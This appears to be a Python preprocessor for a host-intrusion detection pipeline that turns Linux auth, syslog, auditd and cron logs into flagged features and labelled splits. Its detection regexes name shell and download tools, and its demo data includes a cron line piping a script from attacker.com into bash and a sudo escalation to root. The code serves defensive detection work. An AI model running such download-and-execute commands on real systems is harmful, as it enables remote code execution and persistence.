"""
AEGIS AI — Host OS System Logs, SIEM Ingestion & Audit Pipeline Preprocessor Engine
Processes the 5-column Host OS System Logs schema:
[`auth.log`, `syslog`, `journalctl`, `auditd`, `cron`].

Performs PAM/SSH failure density and privilege escalation extraction from `auth.log` (`auth_failure_density`,
`sudo_escalation_flag`), kernel error and OOM score extraction from `syslog`/`journalctl` (`kernel_error_severity`),
auditd syscall anomaly checking (`auditd_syscall_anomaly`), cron persistence scheduled task detection (`cron_persistence_flag`),
formulation of the `host_os_compromise_index`, mapping to the AEGIS 16-Dimensional Feature Vector matrix (`vector_16d`),
and stratified dataset splitting (`70% Train / 15% Validation / 15% Test`).
"""

import os
import re
import math
import logging
from pathlib import Path
from typing import Dict, List, Any, Optional, Union, Tuple

import numpy as np
import pandas as pd

from .base_preprocessor import DataCleaner, MissingValueHandler, DataNormalizer, DatasetSplitter

logger = logging.getLogger("aegis.ai.preprocessing.host_os_logs")
if not logger.handlers:
    handler = logging.StreamHandler()
    formatter = logging.Formatter("[%(asctime)s] [%(levelname)s] [HostOSLogs] %(message)s")
    handler.setFormatter(formatter)
    logger.addHandler(handler)
    logger.setLevel(logging.INFO)


class HostOSLogsPreprocessor:
    """
    Dedicated Preprocessor for Host OS Logs, SIEM & Linux Auditd Telemetry (5 Columns).
    Folder Structure Target: /datasets/AEGIS_Host_OS_Logs/ or /datasets/HostOSLogs/.
    """
    def __init__(self, raw_data_dir: Union[str, Path] = "/datasets/AEGIS_Host_OS_Logs", output_dir: Union[str, Path] = "/datasets/processed/AEGIS_Host_OS_Logs"):
        self.raw_data_dir = Path(raw_data_dir)
        self.output_dir = Path(output_dir)
        self.cleaner = DataCleaner(clip_outliers=True, quantile_lower=0.0005, quantile_upper=0.9995)
        self.missing_handler = MissingValueHandler(strategy="median", categorical_strategy="mode")
        self.normalizer = DataNormalizer(method="minmax", log_transform_cols=["log_entry_length"])
        self.splitter = DatasetSplitter(train_ratio=0.70, val_ratio=0.15, test_ratio=0.15)

        self.auth_fail_patterns = re.compile(r"(failed password|authentication failure|invalid user|pam_unix.*check pass; user unknown)", re.IGNORECASE)
        self.sudo_patterns = re.compile(r"(sudo:\s+.*COMMAND=/bin/(bash|sh|su|python|nc|chmod|chown)|session opened for user root)", re.IGNORECASE)
        self.kernel_err_patterns = re.compile(r"(segfault|out of memory|oom-killer|kernel panic|hardware error|read_error)", re.IGNORECASE)
        self.auditd_syscalls = re.compile(r"(syscall=(59|322|101|102)|exe=\"/bin/(bash|sh|nc)\"|key=\"(rootkit|priv_esc|injection)\")", re.IGNORECASE)
        self.cron_persistence = re.compile(r"(CRON.*CMD.*(/tmp/|/var/tmp/|curl|wget|bash -i|python -c)|REPLACE.*crontab)", re.IGNORECASE)

    def load_raw_dataset(self) -> pd.DataFrame:
        if not self.raw_data_dir.exists():
            return pd.DataFrame()
        files = list(self.raw_data_dir.glob("*.csv")) + list(self.raw_data_dir.glob("*.parquet")) + list(self.raw_data_dir.glob("*.json"))
        if not files:
            return pd.DataFrame()

        df_list = []
        for file_path in sorted(files):
            try:
                if file_path.suffix == ".csv":
                    df_chunk = pd.read_csv(file_path, low_memory=False, on_bad_lines="skip")
                elif file_path.suffix == ".parquet":
                    df_chunk = pd.read_parquet(file_path)
                elif file_path.suffix == ".json":
                    df_chunk = pd.read_json(file_path)
                else:
                    continue
                df_list.append(df_chunk)
            except Exception as e:
                logger.error(f"Failed reading {file_path}: {e}")

        return pd.concat(df_list, ignore_index=True) if df_list else pd.DataFrame()

    def engineer_host_os_log_features(self, df: pd.DataFrame) -> pd.DataFrame:
        """Extracts PAM failures, sudo privilege escalation, auditd syscall anomalies, and cron persistence."""
        logger.info("Extracting host OS compromise indicators from 5-column system log schema...")
        df_feat = df.copy()

        def get_col(candidates: List[str]) -> pd.Series:
            for c in candidates:
                if c in df_feat.columns:
                    return df_feat[c]
                clean_c = c.lower().replace(".", "_")
                if clean_c in df_feat.columns:
                    return df_feat[clean_c]
            return pd.Series("", index=df_feat.index, dtype=object)

        # 1. auth.log (`auth.log`: authentication and privilege escalation records)
        auth_s = get_col(["auth.log", "auth_log", "auth"]).astype(str).fillna("")
        df_feat["auth_failure_density"] = auth_s.apply(lambda l: 1.0 if self.auth_fail_patterns.search(l) else 0.0)
        df_feat["sudo_escalation_flag"] = auth_s.apply(lambda l: 1.0 if self.sudo_patterns.search(l) else 0.0)

        # 2. syslog & journalctl (`syslog`, `journalctl`: system kernel and service events)
        sys_s = get_col(["syslog"]).astype(str).fillna("") + " " + get_col(["journalctl"]).astype(str).fillna("")
        df_feat["kernel_error_severity"] = sys_s.apply(lambda l: 1.0 if self.kernel_err_patterns.search(l) else 0.0)

        # 3. auditd (`auditd`: linux security auditing and syscall execution monitoring)
        audit_s = get_col(["auditd", "audit_log"]).astype(str).fillna("")
        df_feat["auditd_syscall_anomaly"] = audit_s.apply(lambda l: 1.0 if self.auditd_syscalls.search(l) else 0.0)

        # 4. cron (`cron`: scheduled task creation or execution persistence)
        cron_s = get_col(["cron", "crontab"]).astype(str).fillna("")
        df_feat["cron_persistence_flag"] = cron_s.apply(lambda l: 1.0 if self.cron_persistence.search(l) else 0.0)

        # 5. Combined string length for CPU log transformation proxy
        combined_text = auth_s + " " + sys_s + " " + audit_s + " " + cron_s
        df_feat["log_entry_length"] = combined_text.apply(len).astype(float)

        # 6. Composite Host OS Compromise Index (`MITRE T1078, T1053, T1068, T1543`)
        df_feat["host_os_compromise_index"] = np.clip(
            df_feat["sudo_escalation_flag"] * 0.30 +
            df_feat["auditd_syscall_anomaly"] * 0.30 +
            df_feat["cron_persistence_flag"] * 0.25 +
            df_feat["auth_failure_density"] * 0.15 +
            df_feat["kernel_error_severity"] * 0.10,
            0.0, 1.0
        )

        return df_feat

    def engineer_aegis_16d_features(self, df: pd.DataFrame) -> pd.DataFrame:
        logger.info("Synthesizing AEGIS 16-D Feature Vector matrix from Host OS Log attributes...")
        df_16d = pd.DataFrame(index=df.index)

        risk_idx = df.get("host_os_compromise_index", pd.Series(0.0, index=df.index)).astype(float)
        auth_fail = df.get("auth_failure_density", pd.Series(0.0, index=df.index)).astype(float)
        sudo_esc = df.get("sudo_escalation_flag", pd.Series(0.0, index=df.index)).astype(float)
        audit_anom = df.get("auditd_syscall_anomaly", pd.Series(0.0, index=df.index)).astype(float)
        cron_pers = df.get("cron_persistence_flag", pd.Series(0.0, index=df.index)).astype(float)
        kern_err = df.get("kernel_error_severity", pd.Series(0.0, index=df.index)).astype(float)

        len_log = np.log10(df.get("log_entry_length", pd.Series(0.0, index=df.index)).astype(float) + 1.0)
        df_16d["cpu_utilization"] = np.clip(len_log / 4.0, 0.0, 1.0)
        df_16d["memory_utilization"] = kern_err
        df_16d["process_spawn_rate"] = audit_anom
        df_16d["socket_creation_rate"] = cron_pers
        df_16d["failed_login_velocity"] = auth_fail
        df_16d["file_entropy_score"] = np.clip((sudo_esc + audit_anom) / 2.0, 0.0, 1.0)
        df_16d["network_bytes_in"] = np.clip(len_log / 4.0, 0.0, 1.0)
        df_16d["network_bytes_out"] = cron_pers
        df_16d["dns_query_frequency"] = audit_anom
        df_16d["privilege_escalation_flag"] = sudo_esc
        df_16d["unsigned_binary_exec"] = audit_anom
        df_16d["registry_mutation_rate"] = cron_pers
        df_16d["failed_api_auth_rate"] = auth_fail
        
        if "label" in df.columns or "Label" in df.columns:
            label_s = df.get("Label", df.get("label", pd.Series("BENIGN_SYSTEM_LOG", index=df.index))).astype(str).str.upper().str.strip()
            is_threat = ((label_s != "BENIGN") & (label_s != "BENIGN_SYSTEM_LOG") & (label_s != "NORMAL") & (label_s != "0")).astype(float)
        else:
            is_threat = ((risk_idx >= 0.50) | (sudo_esc == 1.0) | (audit_anom == 1.0) | (cron_pers == 1.0)).astype(float)
            label_s = is_threat.apply(lambda x: "HOST_OS_COMPROMISE_OR_PERSISTENCE" if x == 1.0 else "BENIGN_SYSTEM_LOG")

        df_16d["yara_match_severity"] = is_threat * 0.90
        df_16d["mitre_ttp_weight"] = is_threat * 0.95
        df_16d["offline_buffer_backlog"] = 0.0
        df_16d["label"] = label_s.apply(lambda x: "BENIGN_SYSTEM_LOG" if x in ["BENIGN", "NORMAL", "0"] else x)
        return df_16d

    def execute_pipeline(self, df_input: Optional[pd.DataFrame] = None) -> Dict[str, Any]:
        logger.info("=== STARTING HOST OS LOGS PREPROCESSING PIPELINE ===")
        df = df_input if df_input is not None else self.load_raw_dataset()
        if df.empty:
            logger.info("No files found on disk in /datasets/AEGIS_Host_OS_Logs. Initializing baseline demonstration table...")
            df = pd.DataFrame([
                {"auth.log": "Failed password for root from 192.168.1.55 port 4422 ssh2", "syslog": "kernel: [1200.12] normal service check", "journalctl": "systemd[1]: Started Daily Cleanup.", "auditd": "type=SYSCALL msg=audit(1720001): arch=c000003e syscall=0 success=yes", "cron": "CRON[102]: (root) CMD (run-parts /etc/cron.hourly)", "Label": "BENIGN_SYSTEM_LOG"},
                {"auth.log": "sudo: apache : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash", "syslog": "kernel: audit: type=1400 apparmor='STATUS'", "journalctl": "su[8890]: Successful su for root by apache", "auditd": "type=SYSCALL syscall=59 exe=\"/bin/bash\" key=\"priv_esc\"", "cron": "CRON[901]: (apache) CMD (curl http://attacker.com/shell.sh | bash)", "Label": "HOST_OS_COMPROMISE_OR_PERSISTENCE"}
            ])

        df_clean = self.cleaner.clean_dataset(df)
        df_feat = self.engineer_host_os_log_features(df_clean)
        num_cols = [c for c in df_feat.columns if c not in ["label", "auth_log"] and pd.api.types.is_numeric_dtype(df_feat[c])]
        df_imputed = self.missing_handler.fit_transform(df_feat, continuous_cols=num_cols, categorical_cols=["auth_log"])
        df_16d = self.engineer_aegis_16d_features(df_imputed)
        vec_cols = [c for c in df_16d.columns if c != "label"]
        df_normalized = self.normalizer.fit_transform(df_16d, continuous_cols=vec_cols)
        split_report = self.splitter.split_and_save(
            df=df_normalized, target_col="label", output_dir=self.output_dir, dataset_name="AEGIS_Host_OS_Logs"
        )
        logger.info("=== HOST OS LOGS PREPROCESSING PIPELINE COMPLETED SUCCESSFULLY ===")
        return split_report
